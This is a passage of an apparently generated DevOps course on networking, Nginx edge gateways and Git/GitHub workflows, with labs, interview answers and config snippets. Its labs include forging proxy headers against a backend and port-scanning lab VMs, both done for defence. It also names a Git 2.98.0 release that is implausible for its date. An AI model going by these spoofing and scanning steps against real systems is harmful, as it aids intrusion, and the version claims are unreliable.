2. **`curl` Latency Decomposition:** Run `curl -w` against three public HTTPS sites and record `dns`, `tcp`, `tls`, `ttfb`, and `total`. Run a second time against a warm host and observe keep-alive / cache impact.
3. **DNS Hierarchy Trace:** Run `dig +trace` on a public domain and annotate the exact Root → TLD → Authoritative NS delegation chain plus TTL values.
4. **OSI Incident Tagging:** Classify five real errors into OSI/TCP-IP layers: `NXDOMAIN`, `Connection refused`, `Connection timed out`, `SSL_ERROR_BAD_CERT_DOMAIN`, and `HTTP 504 Gateway Timeout`.

### Intermediate Exercises
5. **Deploy Project 02 Locally or on Ubuntu VM:** Run `mock_backends.py` (or both Maven Spring Boot services), configure Nginx with `generate_dev_certs.sh`, test load balancing across `order-01`/`order-02`, verify `/actuator/health` returns `403`, and confirm `/healthz` returns `200`.
6. **Header-Spoofing Proof:** Send forged `X-Forwarded-For` and `X-Forwarded-Proto: http` headers directly to backend port `8081` (observe spoof succeeds!) vs. through Nginx `443` (observe edge overwrites them!).
7. **`tcpdump` Loopback Inspection:** Capture traffic on `lo` port `8081` while issuing 5 `curl` requests through Nginx **with** vs. **without** `keepalive 32;`. Count `SYN` packets—prove how keep-alive eliminates connection churn!
8. **`nftables` Safe Lab Ruleset:** Load `firewall/nftables-edge.conf` inside a snapshot-backed disposable VM (after verifying SSH rule!). Run `nmap` / `nc -vz` from another VM against ports `22`, `80`, `443`, `8081`, and `8083` and verify only `22`, `80`, `443` respond.

### Advanced Exercises
9. **Enable HTTP/3 (QUIC) on Nginx:** Uncomment `listen 443 quic reuseport; http3 on;` + `Alt-Svc: h3=":443"; ma=86400`, open `UDP/443` in `nftables`, and confirm both TCP HTTP/2 and UDP HTTP/3 negotiate cleanly (note: check `nginx -V` includes `--with-http_v3_module`).
10. **Simulate Streaming SSE Through Nginx:** Add a tiny FastAPI or Python SSE endpoint emitting 1 chunk/sec for 10 seconds on `127.0.0.1:8000/api/v1/ai/stream`. Compare client receipt timings with `proxy_buffering on;` (stalls!) vs. `proxy_buffering off;` (real-time tokens!).
11. **WireGuard Two-Node Private Admin Mesh:** Pair two lab VMs over WireGuard (`10.99.0.1/24` ↔ `10.99.0.2/24`), move SSH / `/actuator` access strictly to `iifname "wg0"`, verify zero public exposure, and measure latency with `ping` + `iperf3`.
12. **MTLS (Mutual TLS) Proof of Concept:** Create a lab CA, sign both server and client certs with SAN/EKU extensions, add `ssl_client_certificate` + `ssl_verify_client on;` on an internal `/admin` location, and verify unauthenticated clients fail handshake while valid client-cert requests succeed.

---

## 2.17 Interview Preparation (Section I)

### Fundamental Questions

**Q1. Walk through what happens from typing `https://api.nexusflow.example` in a browser until the JSON response renders.**  
*Answer:* (1) Browser checks local/OS DNS cache → `systemd-resolved` → recursive resolver → Root → TLD → Authoritative NS returns `A`/`AAAA` record (TTL). (2) Routing table (`ip route get`) selects egress interface; ARP/NDP resolves gateway MAC. (3) TCP 3-way handshake (`SYN`/`SYN-ACK`/`ACK`) on port `443` (or QUIC/UDP for HTTP/3). (4) **TLS 1.3 1-RTT handshake** sends SNI + ALPN (`h2`), verifies X.509 chain/SAN/expiry, derives symmetric AEAD keys. (5) Encrypted HTTP/2 `GET` reaches Nginx, which sanitizes headers, selects upstream (`least_conn`), forwards over pooled HTTP/1.1 keep-alive to Spring Boot, returns JSON response with security headers, and browser renders.

**Q2. What is the difference between `Connection refused` and `Connection timed out`?**  
*Answer:* `Connection refused` means packets reached the target OS and the kernel actively returned a **TCP `RST`**—no process is listening on that IP:port (or firewall uses `REJECT`). `Connection timed out` means packets vanished with **zero reply**—almost always a stateful firewall, Security Group, NACL, or blackhole route silently dropping traffic.

**Q3. How many usable IPs exist in a `/24` vs `/20` subnet on standard Linux vs. inside an AWS VPC?**  
*Answer:* A `/24` has `2^8 = 256` addresses (`254` usable normally, **`251` usable in AWS** because AWS reserves `.0`, `.1` router, `.2` DNS, `.3` future, `.255` broadcast). A `/20` has `2^12 = 4,096` addresses (`4,094` usable normally, **`4,091` in AWS**—great for EKS VPC CNI pod density!).

### Intermediate Questions

**Q4. Why is HTTP/3 (QUIC) faster than HTTP/2 on lossy mobile networks?**  
*Answer:* HTTP/2 eliminated *application-layer* head-of-line blocking by multiplexing streams, but all streams still share **one TCP connection**. If a single packet drops, the kernel holds *every* stream until retransmission arrives (**TCP HoL blocking**). HTTP/3 runs **QUIC over UDP** with independent encrypted streams and built-in TLS 1.3—losing a packet in stream A never stalls stream B, and connection IDs survive Wi-Fi→5G IP roaming!

**Q5. Why did Nginx deprecate `listen 443 ssl http2;`?**  
*Answer:* Starting with Nginx 1.25.1 (and standard in 1.30.x), HTTP/2 moved to a standalone directive (**`http2 on;`**) so HTTP/2 settings apply consistently across virtual servers instead of being coupled per-socket on the `listen` line (matching `http3 on;`).

**Q6. What is SNI, and why do multi-tenant HTTPS gateways fail without it?**  
*Answer:* *Server Name Indication* transmits the target hostname inside the plaintext TLS `ClientHello` **before** encryption starts. Without SNI, a server hosting 50 domains on one IP (`443`) cannot tell which TLS certificate to present, breaking verification.

**Q7. Explain `proxy_buffering off;` and why AI/LLM engineers care deeply about it.**  
*Answer:* Nginx buffers backend responses into memory/disk by default so fast backends finish quickly and free worker threads from slow mobile clients. However, for **Server-Sent Events (SSE)** or streaming LLM token output, buffering holds back tokens until the buffer fills or response finishes—making time-to-first-token (TTFT) feel frozen! Setting `proxy_buffering off; proxy_cache off; proxy_read_timeout 300s;` streams every token immediately.

### Advanced & Security Questions

**Q8. Why does a certificate work in Chrome/macOS yet fail with `PKIX path building failed` in Java or `CERTIFICATE_VERIFY_FAILED` in Python?**  
*Answer:* Almost always an **incomplete certificate chain** (server served only the leaf cert without intermediate CA cert(s), i.e., `cert.pem` instead of `fullchain.pem`). Browsers often fetch missing intermediates via AIA chasing or cache them; Java, Python, Go, and `curl` reject incomplete chains strictly! Also check SAN matching and host clock skew (`chrony`).

**Q9. Explain `X-Forwarded-*` spoofing and how Spring Boot 4.2 handles forwarded headers safely.**  
*Answer:* Clients can send arbitrary `X-Forwarded-For: 10.0.0.1` or `X-Forwarded-Proto: https` headers. If an app trusts them blindly, attackers spoof client IPs (bypassing rate limits/audit logs) or protocol checks. At the **public edge**, Nginx must **overwrite** `X-Forwarded-For`, `X-Real-IP`, `X-Forwarded-Proto`, `X-Forwarded-Host`, and clear RFC 7239 `Forwarded`. On **Spring Boot 4.2+**, configure `server.request.header.forwarded.strategy: web-server` (or `framework` when `X-Forwarded-Prefix` rewriting is needed)—never mix it with deprecated `server.forward-headers-strategy`—and restrict backend access strictly to the trusted proxy!

**Q10. Why does `TIME_WAIT` accumulate on reverse proxies under load, and how do you eliminate it?**  
*Answer:* The side that initiates TCP `FIN` holds `TIME_WAIT` for `2×MSL` (~60s on Linux) to prevent stale packets from corrupting recycled 5-tuples. Without pooling, Nginx opens and closes a fresh ephemeral port to Spring Boot on every HTTP request, exhausting `32768–60999` (~28k ports) at ~450–500 req/s! Enabling **`upstream { keepalive 32; }`** + **`proxy_http_version 1.1;`** + **`proxy_set_header Connection "";`** reuses persistent backend sockets and cuts `TIME_WAIT` near zero.

**Q11. Why must you NEVER block all ICMPv6 traffic in `nftables` or Security Groups?**  
*Answer:* IPv6 relies on **ICMPv6** for **Neighbor Discovery Protocol (NDP)** (replacing ARP) and **Path MTU Discovery** (*Packet Too Big* messages). Dropping all ICMPv6 breaks basic neighbor resolution and silently stalls large TLS/data transfers (PMTU blackholes!).

### Scenario-Based & Troubleshooting Questions

**Q12. Scenario: Users suddenly report `502 Bad Gateway` on `/api/v1/orders`, while `/healthz` returns `200 OK` and `curl http://127.0.0.1:8081/api/v1/orders` works locally on RHEL.**  
*Answer:* Because `/healthz` is served locally by Nginx and direct loopback `curl` succeeds, the JVM is healthy—so the block sits **between Nginx and loopback**. On **RHEL 9/10**, suspect **SELinux** blocking Nginx outbound connects (`getsebool httpd_can_network_connect` → `off`, confirmed via `ausearch -m avc -ts recent` and fixed with `sudo setsebool -P httpd_can_network_connect 1`)! Also check Nginx `error.log` for exact error (`Permission denied` vs `Connection refused`).

**Q13. Scenario: Large PDF uploads for a RAG ingestion API return `413 Payload Too Large` immediately, without ever hitting FastAPI logs.**  
*Answer:* Nginx defaults to **`client_max_body_size 1m;`**. Raise `client_max_body_size` deliberately *only* on the upload location (e.g., `25m;`), increase `client_body_timeout`, and consider **presigned S3 direct uploads** (Phase 11/19) so multi-hundred-MB files never tie up edge proxy workers!

**Q14. Scenario: `curl` to an external API takes 5.2 seconds consistently inside Kubernetes, while `curl` with a trailing dot (`api.example.com.`) takes 180 ms.**  
*Answer:* Classic **`ndots:5`** DNS search-domain amplification! With fewer than 5 dots, glibc tries appending every search domain in `/etc/resolv.conf` before resolving the absolute name; if one search-domain lookup times out (~5s UDP retry), every call stalls. Fix by tuning `dnsConfig.options: [{name: ndots, value: "2"}]`, fixing slow CoreDNS upstream, or using FQDN trailing dots where appropriate.

### Architecture Design Question

**Q15. Design the network architecture for a multi-tenant SaaS + AI platform serving global browsers, Spring Boot microservices, PostgreSQL, Kafka, and GPU-hosted LLM streaming endpoints.**  
*Answer:* (1) **Addressing:** Non-overlapping RFC 1918 VPC CIDR (`10.20.0.0/16`) split into public edge `/24`s, large `/20` private app/EKS subnets (for pod IP headroom), `/24` data subnets, and `/22` GPU subnets, dual-stack IPv6 ready. (2) **Edge:** Global CDN/WAF + TLS 1.3 + HTTP/2 (HTTP/3 optional) terminating at L7 ALB/Envoy gateway, enforcing rate limits (req/s on REST, **tokens/min** on LLM routes!), anti-spoofing headers, and separate **unbuffered SSE route** (`proxy_buffering off;`, longer read timeouts). (3) **East-West & Security:** Default-deny Security Groups + `nftables` / K8s NetworkPolicies, private VPC endpoints (avoiding NAT GW data fees!), **mTLS** inside the cluster, zero public `/actuator` or DB ports, **WireGuard / AWS SSM** for admin ops, and structured JSON edge logs (`$request_time` vs `$upstream_response_time`) shipped to Loki/ELK with correlation IDs.

---

<!-- SOURCE: chapters/phase_02_networking/07_phase02_summary_and_references.md -->

# Phase 02 Summary, Checkpoints, and Handoff to Phase 03

## Topics Covered (All 20 of 20 Completed)

| # | Topic | Section |
| :---: | :--- | :---: |
| 1–2 | OSI 7-Layer & TCP/IP 4-Layer Models, Encapsulation | 2.1 |
| 3–4 | IPv4, IPv6, Private/Docs Ranges, Subnetting & CIDR (incl. AWS 5-IP rule) | 2.2 |
| 5 | DNS Resolution Sequence, Record Types, `systemd-resolved`, `ndots:5` preview | 2.3 |
| 6–8 | DHCP (DORA), ARP/NDP, Routing & Longest-Prefix Match (`iproute2`) | 2.4 |
| 9 | TCP vs UDP, 3-Way Handshake, `TIME_WAIT`, CUBIC/BBR, RST vs Timeout | 2.5 |
| 10 | HTTP/1.1, HTTP/2 (`http2 on;`), HTTP/3 QUIC, Status Codes & Idempotency | 2.6 |
| 11 | TLS 1.3 Handshake (OpenSSL 3.5 LTS), SNI, SAN, ALPN, Cert Chains, mTLS | 2.7 |
| 12–13 | Ports, Sockets, `epoll`, Unix Domain Sockets, NAT (SNAT/DNAT/PAT) | 2.8 |
| 14 | Firewalls (`nftables` replacing `iptables` on Ubuntu 26.04, `ufw`, ICMPv6 rule) | 2.9 |
| 15–16 | Reverse Proxies, L4 vs L7 LB, Algorithms, Health Checks, SSE Buffering | 2.10 |
| 17 | VPNs: WireGuard vs OpenVPN vs IPsec | 2.11 |
| 18–20 | Layered Troubleshooting, `curl`, `ping`, `dig`, `traceroute`/`mtr`, `tcpdump`, Wireshark | 2.12 |

## Teaching Standard Checklist (A–I)

- [x] **A. Fundamentals** — layered models, protocol internals, packet headers, state machines
- [x] **B. Architecture** — 7 Mermaid diagrams (OSI/TCP-IP, DNS sequence, TCP handshake, TLS 1.3 handshake, Netfilter hooks, L3→L7 triage flowchart, Project 02 gateway & anti-spoofing sequence)
- [x] **C. Technical Implementation** — verified Dec 2026 configs (NGINX 1.30 `http2 on;`, OpenSSL 3.5, Spring Boot 4.2.1 `server.request.header.forwarded`, `nftables`, WireGuard, `curl`/`dig`/`tcpdump` labs)
- [x] **D. Industry-Level Application** — startup → SaaS → FinTech → AI/SSE streaming patterns
- [x] **E. Trade-Off Analysis** — Nginx vs HAProxy vs Envoy vs Caddy, edge vs mTLS, `nftables` vs `ufw` vs SGs, HTTP/2 vs HTTP/3, WireGuard vs OpenVPN vs IPsec
- [x] **F. Troubleshooting** — layered flowchart, `TIME_WAIT`, `502`/`504`/`413`/`ndots:5`, SELinux `httpd_can_network_connect`, packet capture hygiene
- [x] **G. Production Best Practices** — TLS, anti-spoofing, keep-alive pooling, SSE tuning, JSON access logs, FinOps NAT note
- [x] **H. Practical Exercises** — 12 graded drills (4 beginner, 4 intermediate, 4 advanced)
- [x] **I. Interview Preparation** — 15 detailed Q&A (fundamental through architecture design)

## Project 02 Deliverables

- **Project:** *NexusFlow Edge Gateway* (`projects/phase-02-nginx-reverse-proxy/`)
- **Artifacts:** NGINX 1.30 config + 3 reusable snippets, `nftables` edge ruleset, WireGuard template, `systemd` drop-in, two Java 25 / Spring Boot 4.2.1 microservices, SAN cert generator, `net_diag.sh`, static validator (`test_nginx_config.py`), Python mock cluster (`mock_backends.py`), and passing automated tests (`5/5 OK`).
- **Dependency Handoff to Phase 03:** With Linux (Phase 01) and Networking/Nginx (Phase 02) established, **Phase 03 (Git, GitHub and Professional Development Workflows)** puts all NexusFlow application code, Nginx configs, and Phase 01 toolkit scripts under disciplined version control, branching, PR reviews, branch protection, Git hooks, semantic versioning, and GitHub Actions foundations!

## Ready for Next Phase

When you are ready to proceed, reply:

```text
CONTINUE TO PHASE 03
```

---

<!-- SOURCE: chapters/phase_03_git_github/01_part1_architecture_internals_objects.md -->

# Phase 03 — Git, GitHub and Professional Development Workflows

> **Verified Phase 03 Baseline (December 2026):**  
> **Git:** Upstream **2.98.0** (preparing for **Git 3.0** defaults: **SHA-256**, **reftable**, `main`); local validation runner **Git 2.56.1**  
> **GitHub Governance:** **Repository Rulesets** (superseding classic branch protection), Push Protection, `CODEOWNERS`, **`actions/checkout@v7`** (Node 24 + fork-PR hardening)  
> **Phase Project:** `projects/phase-03-github-team-workflow/` — *NexusFlow Professional GitHub Team Workflow*

---

## 3.1 Git Architecture and Internals (Topics 1–2)

### A. Fundamentals

**Git** is a **distributed, content-addressable filesystem** layered with a **Directed Acyclic Graph (DAG)** of immutable snapshots. Unlike legacy centralized VCS tools (Subversion/CVCS) that stored deltas on a single server, every developer clone holds the **entire verifiable repository history** locally—making branching, diffing, committing, and offline work near-instant.

**The Three Core Guarantees:**
1. **Integrity:** Every object's ID is a cryptographic hash of its type, size, and content (`SHA-1` legacy 40-hex; **`SHA-256` 64-hex** opt-in since Git 2.29 and default in upcoming **Git 3.0**!). Flip a single bit and the hash breaks.
2. **Immutability:** You never "edit" a commit—amend/rebase/cherry-pick create **new** commit objects; old ones linger until garbage collection (`git gc`, protected by `reflog`).
3. **Snapshots, not diffs:** Each commit points to a **tree** referencing the full state of every file (unchanged files reuse identical `blob` hashes—zero duplication!).

### B. Internal Object Store & `.git/` Architecture

```mermaid
flowchart TB
    subgraph W["Four Logical Areas"]
        WD["Working Directory (Checked-out Files)"]
        IDX["Staging Area / Index (.git/index)"]
        LOC["Local Repository (.git/objects + refs)"]
        REM["Remote Repository (origin on GitHub)"]
        WD -- "git add" --> IDX
        IDX -- "git commit" --> LOC
        LOC -- "git push" --> REM
        REM -- "git fetch / pull" --> LOC
        LOC -- "git switch / restore" --> WD
    end

    subgraph DAG["Immutable Object Graph (.git/objects)"]
        HEAD["HEAD -> refs/heads/main"]
        C2["Commit 2 (parent=C1, author, msg)"]
        C1["Commit 1 (parent=none, author, msg)"]
        T2["Tree (root directory snapshot)"]
        B1["Blob: app.yml (unchanged! reused)"]
        B2["Blob: OrderService.java (v2)"]
        TAG["Annotated Tag v1.0.0 (tagger, msg, GPG/SSH sig)"]
        HEAD --> C2
        TAG --> C2
        C2 --> C1
        C2 --> T2
        T2 --> B1
        T2 --> B2
    end
```

**Four Git Object Types:**
- **`blob`:** Raw file bytes (no filename, no permissions!).
- **`tree`:** Directory listing mapping `mode + name → blob/tree hash`.
- **`commit`:** Pointer to root `tree`, zero/one/more parent commit hashes, author/committer + timestamp, message, and optional signature.
- **`tag`:** Annotated tag object pointing to a commit (with tagger metadata, message, and optional signature).

> **Modern Shift — Approaching Git 3.0 (Git 2.98.0 Baseline, Dec 2026):**  
> Upstream Git is finalizing three historic default transitions for **Git 3.0**—all testable today on Git 2.45+ (including local 2.56.1):
> - **SHA-256 object format** (replaces collision-weakened SHA-1).
> - **`reftable` reference backend** (replaces loose `refs/heads/*` files and `packed-refs`, fixing Windows/macOS case-insensitive branch collisions like `Feature/A` vs `feature/a` and accelerating repos with tens of thousands of refs!).
> - **Default branch `main`** (replacing `master`).
> ```bash
> git init --object-format=sha256 --ref-format=reftable my-modern-repo
> ```

### C. Inspecting Git Internals Live

```bash
# Inspect HEAD, latest commit object, root tree, and reflog safety net
cat .git/HEAD
git cat-file -t HEAD
git cat-file -p HEAD
git ls-tree HEAD
git reflog -n 10
```

---

## 3.2 Working Directory, Staging Area, and Commits (Topics 3–4)

### A. Why the Staging Area (`index`) Exists

The staging area lets you craft **clean, atomic commits** (one logical change per commit) even when your working tree holds two unrelated edits plus temporary debug prints:
- `git add -p` interactively stages **individual hunks** inside the same file.
- `git restore --staged <file>` unstages cleanly without losing working-tree edits.
- `git restore <file>` discards unstaged working-tree edits *(destructive—cannot be recovered via reflog!)*.

### C. Atomic Commits, Conventional Commits 1.0 & Commit Signing

**Conventional Commits Format:** `<type>[optional scope][!]: <description>`
- `feat(orders): add idempotency key validation` → bumps **`MINOR`**
- `fix(nginx): overwrite RFC 7239 Forwarded header` → bumps **`PATCH`**
- `feat(api)!: change /orders response envelope` (or footer `BREAKING CHANGE:`) → bumps **`MAJOR`**
- `docs:`, `test:`, `refactor:`, `perf:`, `ci:`, `build:`, `chore:`, `revert:`

**SSH Commit Signing (Simpler Than GPG — Reuses Phase 01 Ed25519 Key!):**
```bash
# Configure global hygiene + SSH commit signing (Git 2.34+)
git config --global init.defaultBranch main
git config --global pull.ff only                 # Prevent accidental surprise merge commits on pull!
git config --global fetch.prune true               # Auto-clean deleted remote tracking refs
git config --global merge.conflictstyle zdiff3     # Show base + ours + theirs during conflicts!
git config --global rerere.enabled true            # Remember repeated conflict resolutions
git config --global gpg.format ssh
git config --global user.signingkey ~/.ssh/id_ed25519_nexus.pub
git config --global commit.gpgsign true
```

> **Windows + Linux Cross-Platform Hygiene (`.gitattributes`):**  
> Never let Windows checkouts silently convert `.sh` scripts to CRLF (`\r\n`)—Linux fails immediately with `/usr/bin/env: 'bash\r': No such file or directory`. Commit a `.gitattributes` file (`*.sh text eol=lf`, `Dockerfile text eol=lf`, `Makefile text eol=lf`) to guarantee Unix line endings everywhere!

---

<!-- SOURCE: chapters/phase_03_git_github/02_part2_branching_merging_rebasing_tags.md -->

# Phase 03 (Part 2) — Branching, Merging, Rebasing, Cherry-Picking, Conflicts, and Tags

## 3.3 Branching and Merging (Topics 5–6)

### A. Branches Are Just 41-Byte Ref Pointers

Creating a Git branch does **not** copy files—it writes a single commit hash into `.git/refs/heads/<name>` (or a record inside `reftable`), making branch creation O(1) and virtually free.

```mermaid
flowchart LR
    subgraph FF["Fast-Forward Merge"]
        F1["A"] --> F2["B (main before)"]
        F2 --> F3["C (feature)"]
        F3 -. "main pointer advances" .-> F3
    end

    subgraph M3["3-Way Merge (--no-ff)"]
        M1["A"] --> M2["B (main)"]
        M1 --> M3F["C (feature)"]
        M2 --> MM["M (merge commit, 2 parents)"]
        M3F --> MM
    end

    subgraph SQ["Squash Merge (PR default)"]
        S1["A"] --> S2["B (main)"]
        S2 --> S3["C' (single clean commit = C1+C2+C3)"]
    end
```

| Merge Strategy | Git Command / GitHub Button | History Shape | Best When |
| :--- | :--- | :--- | :--- |
| **Fast-Forward** | `git merge --ff-only feat` | Linear, zero merge commit | Small linear personal branches |
| **3-Way Merge Commit** | `git merge --no-ff feat` | Preserves branch topology + 2-parent merge commit | Release branches / audit trails needing grouped history |
| **Squash & Merge** | `git merge --squash feat` | Linear `main`, 1 Conventional Commit per PR | **Most SaaS/product teams** (keeps `main` clean & `git revert`-friendly!) |
| **Rebase & Merge** | GitHub Rebase merge | Linear `main`, keeps every atomic commit | Disciplined teams writing spotless commits before PR |

## 3.4 Rebasing & Cherry-Picking (Topics 7–8)

### A. Rebase — Rewriting Your Feature Base

`git rebase main` replays your branch's commits **on top of** the latest `main`, creating brand-new commit hashes.

> **The Golden Rule of Rebasing:** **NEVER rebase commits that others have already pulled from a shared branch (`main`, `release/*`).** Rewriting shared history fractures collaborators' DAGs. Rebase only *your own* feature branch, and always push rewritten feature branches with **`--force-with-lease`** (refuses to overwrite if a teammate pushed meanwhile!), **never** bare `--force`.

```bash
# Clean up messy WIP commits before opening a PR (interactive rebase)
git fetch origin
git rebase origin/main
git rebase -i HEAD~3        # pick / reword / squash / fixup / drop
git push --force-with-lease origin feat/order-idempotency
```

### B. Cherry-Picking (Targeted Hotfix Backports)

`git cherry-pick -x <commit-sha>` copies a single fix onto a maintenance branch (e.g., applying a critical security fix from `main` to `release/1.4`) and appends `(cherry picked from commit <sha>)` for audit provenance. Avoid cherry-picking entire feature streams—prefer merges or trunk-based roll-forwards.

## 3.5 Conflict Resolution & Recovery (Topic 9)

With `merge.conflictstyle = zdiff3`, Git displays **three** sections: `<<<<<<< HEAD` (ours), `||||||| base` (common ancestor — makes intent *immediately* obvious!), and `>>>>>>> incoming` (theirs).

```bash
# Safe conflict workflow
git status                               # Identify unmerged files
# Edit markers carefully (resolve semantic logic, not just text!)
git add path/to/resolved_file
git rebase --continue                    # (or `git commit` for merge)

# Bail out cleanly if lost
git merge --abort   # or: git rebase --abort

# Rescue a "deleted" branch or botched rebase via reflog (usually retained 30-90 days!)
git reflog -n 15
git branch rescue-branch HEAD@{3}
```

> **Binary Conflicts (Images, PDFs, ML Weights):** Never try to line-merge binaries! Resolve with `git checkout --ours file` or `--theirs file`, and keep large datasets/model weights **out of Git** (use **DVC / S3 / HF Hub** in Phase 16 — Git slows catastrophically with multi-GB binary blobs!).

## 3.6 Git Tags (Topic 10)

| Type | Command | Stored As | Production Use |
| :--- | :--- | :--- | :--- |
| **Lightweight** | `git tag tmp-check` | Simple pointer (no metadata) | Temporary local bookmarks only |
| **Annotated** | `git tag -a v1.2.0 -m "Release 1.2.0"` | Full immutable tag object (author, date, message) | **All official releases** |
| **Signed Annotated** | `git tag -s v1.2.0 -m "Release 1.2.0"` | Annotated + SSH/GPG signature | Regulated/supply-chain releases (verify via `git tag -v v1.2.0`!) |

Never move or force-push a published release tag (`v1.2.0`)—if a bug exists, publish `v1.2.1`! Protect `v*` tags with a **GitHub Tag Ruleset**.

---

<!-- SOURCE: chapters/phase_03_git_github/03_part3_workflows_prs_rulesets_hooks_semver.md -->

# Phase 03 (Part 3) — Branching Strategies, PRs, Rulesets, Hooks, SemVer, and GitHub Actions Intro

## 3.7 GitFlow vs. Trunk-Based Development (Topics 11–12)

```mermaid
flowchart LR
    subgraph TBD["Trunk-Based Development (High-Performing SaaS / DORA Elite)"]
        TM1["main (always deployable!)"] --> TF1["feat/short-lived (<2 days)"]
        TF1 -- "PR + CI + Flag" --> TM2["main"]
        TM2 --> TAG["tag v1.4.0 -> Deploy"]
    end

    subgraph GF["GitFlow (Versioned SDKs / Long-Lived On-Prem Releases)"]
        GD["develop"] --> GFB["feature/*"]
        GFB --> GD
        GD --> GR["release/2.1"]
        GR --> GM["main (tagged v2.1.0)"]
        GM --> GH["hotfix/2.1.1"]
        GH --> GM
        GH -. "back-merge" .-> GD
    end
```

- **GitFlow:** Multiple permanent branches (`main`, `develop`, `release/*`, `hotfix/*`). Heavy merge overhead; **useful mainly** for packaged desktop/on-prem/mobile software maintaining multiple concurrent major versions (e.g., PostgreSQL 15/16/17 or RHEL 9/10).
- **Trunk-Based Development (TBD):** Single `main` trunk always kept green & releasable; tiny short-lived branches (`< 1–2 days`), **feature flags** decoupling *deployment* from *release*, automated CI gates. Strongly correlated with elite **DORA metrics** (high deployment frequency, low lead time for changes, low change failure rate, fast MTTR).

## 3.8 Pull Requests & Code Reviews (Topics 13–14)

- **Small PRs win:** Research consistently shows review defect detection plummets past **~400 lines changed**. Split refactors from behavior changes; use **Draft PRs** for early architecture feedback and **stacked PRs** for dependent changes.
- **High-signal review checklist:** (1) Correctness & edge cases, (2) Security (secrets, injection, authz, least privilege), (3) Failure handling (timeouts, retries, idempotency), (4) Observability (logs/metrics), (5) Tests covering failure paths, (6) Rollback/migration safety (expand-and-contract DB changes!).
- **`CODEOWNERS` (`.github/CODEOWNERS`):** Auto-assigns owning teams to paths—paired with a Ruleset requiring code-owner approval so nobody merges IAM, `nftables`, or production DB changes unreviewed!

## 3.9 GitHub Repository Rulesets & Administration (Topics 15 & 19)

> **Modern Shift — Repository Rulesets Supersede Classic Branch Protection:**  
> Always configure **Rulesets** (`Settings → Rules → Rulesets`) on modern GitHub repos/orgs:
> - **Layering:** Multiple overlapping rulesets stack (strictest wins—unlike classic single-rule branch protection).
> - **Evaluation Mode:** Dry-run rules against real team traffic before flipping to **Active**.
> - **Tag & Push Protection:** Protect `v*` tags from force-push/deletion, block oversized files, enforce path restrictions.
> - **Secret Scanning + Push Protection:** Blocks plaintext AWS keys, GitHub tokens, OpenAI keys, and private keys **before** the push even enters Git history!
> - **Additional Enterprise Controls:** Enforce org MFA/SSO, signed commits, Dependabot alerts & version updates (`.github/dependabot.yml`), disable `Allow GitHub Actions to approve PRs`, and restrict third-party Actions allow-lists.

## 3.10 Git Hooks (Topic 16)

Git invokes executable scripts at lifecycle events—**fail fast locally** before pushing broken code to CI:
- **Client-side** (`core.hooksPath .githooks` — bypassable with `--no-verify`, so **NEVER rely on hooks as a security boundary alone; always mirror checks in CI/Rulesets!**):
  - `pre-commit`: syntax checks (`bash -n`, `py_compile`), secret regex scan, block files > 1 MiB.
  - `commit-msg`: enforce Conventional Commits format.
  - `pre-push`: prevent accidental direct pushes to `main` or `master`.
- **Server-side** (GitHub Rulesets / enterprise pre-receive hooks on GHES): **unbypassable** enforcement.

## 3.11 Semantic Versioning 2.0.0 & Release Management (Topics 17–18)

**Format:** `MAJOR.MINOR.PATCH[-prerelease][+build]` (e.g., `2.4.1`, `3.0.0-rc.1`)
- **`MAJOR` (`X.0.0`):** Breaking public API/contract change (`feat!:` / `BREAKING CHANGE:`).
- **`MINOR` (`0.X.0`):** Backwards-compatible new capability (`feat:`).
- **`PATCH` (`0.0.X`):** Backwards-compatible bug/security fix (`fix:` / `perf:` optional).

**Release Checklist:** Keep `CHANGELOG.md` automated from Conventional Commits → run full CI + security scan → tag `vX.Y.Z` (signed, protected by Tag Ruleset) → publish GitHub Release with release notes & SHA-256 checksums / SBOM (Phase 15) → deploy via immutable artifact (never rebuild differently per env!).

## 3.12 Introduction to GitHub Actions (Topic 20 — Bridge to Phase 07)

**GitHub Actions** turns repository governance into automated enforcement: every PR triggers an isolated ephemeral runner executing checks required by your **Repository Ruleset** before the **Merge** button unlocks.

> **Critical 2026 Security Update — `actions/checkout@v7`:**  
> `actions/checkout@v7` (Node 24 runtime, replacing deprecated Node 20 runners) hardens against **"pwn request"** exploits by **refusing by default** to check out untrusted fork PR code inside `pull_request_target` or `workflow_run` workflows unless explicitly opted in (`allow-unsafe-pr-checkout: true`). Full triggers, matrices, reusable workflows, OIDC/AWS, Docker, K8s, and deep security hardening are covered in **Phase 07**.

```yaml
# Minimal PR quality gate preview (.github/workflows/pr-quality-gate.yml)
name: PR Quality Gate
on:
  pull_request:
    branches: [main]

permissions:
  contents: read   # Least-privilege GITHUB_TOKEN!

concurrency:
  group: pr-${{ github.ref }}
  cancel-in-progress: true

jobs:
  lint-and-test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - name: Run Python workflow tests
        run: python3 -m unittest discover -s projects/phase-03-github-team-workflow/tests -v
```

---

<!-- SOURCE: chapters/phase_03_git_github/04_industry_tradeoffs_best_practices.md -->

# Phase 03 (Part 4) — Industry Application, Trade-Offs, and Production Best Practices

## 3.13 Industry-Level Application (Section D)

| Organization / Workload | Preferred Workflow | Key Governance Controls |
| :--- | :--- | :--- |
| **Startups** | GitHub Flow / lightweight TBD | Squash merge, 1 review, push protection, automated PR test check |
| **B2B SaaS** | Trunk-Based Dev + feature flags | Rulesets on `main`, `CODEOWNERS`, SemVer releases, automated Dependabot |
| **FinTech / Regulated** | TBD or gated `release/*` (SOC2/PCI) | **Signed commits/tags**, 2 approvals (no self-merge), audit logs, immutable artifacts, separation of duties (author != deployer) |
| **Open-Source Projects** | Fork + PR model | `actions/checkout@v7` fork protection, `DCO`/CLA checks, strict third-party Action allow-lists |
| **Enterprise Monorepos** | TBD + path-filtered CI + merge queue | `CODEOWNERS` per team, **GitHub Merge Queue** preventing broken `main`, `reftable` scale |
| **AI / ML Engineering** | Code in Git; **datasets/models in DVC/S3/HF Hub!** | Never commit `.pt`/`.safetensors`/`.parquet` (>100 MB breaks Git!), track hashes/pointers + prompt/eval configs in Git (Phase 16!) |

---

## 3.14 Comprehensive Trade-Off Analyses (Section E)

### E.1 Branching Models: Trunk-Based Development vs. GitHub Flow vs. GitFlow

| Criterion | **Trunk-Based Dev** | **GitHub Flow** | **GitFlow** |
| :--- | :--- | :--- | :--- |
| **Release velocity** | **Highest** (daily/hourly CD) | High (continuous) | Slow (batch releases) |
| **Merge conflict pain** | **Lowest** (tiny branches) | Low | High (`develop` ↔ `release` ↔ `hotfix`) |
| **Parallel major versions** | Harder (needs release branches only when forced) | Moderate | **Built-in** |
| **CI/feature-flag maturity needed** | **High** | Medium | Low |

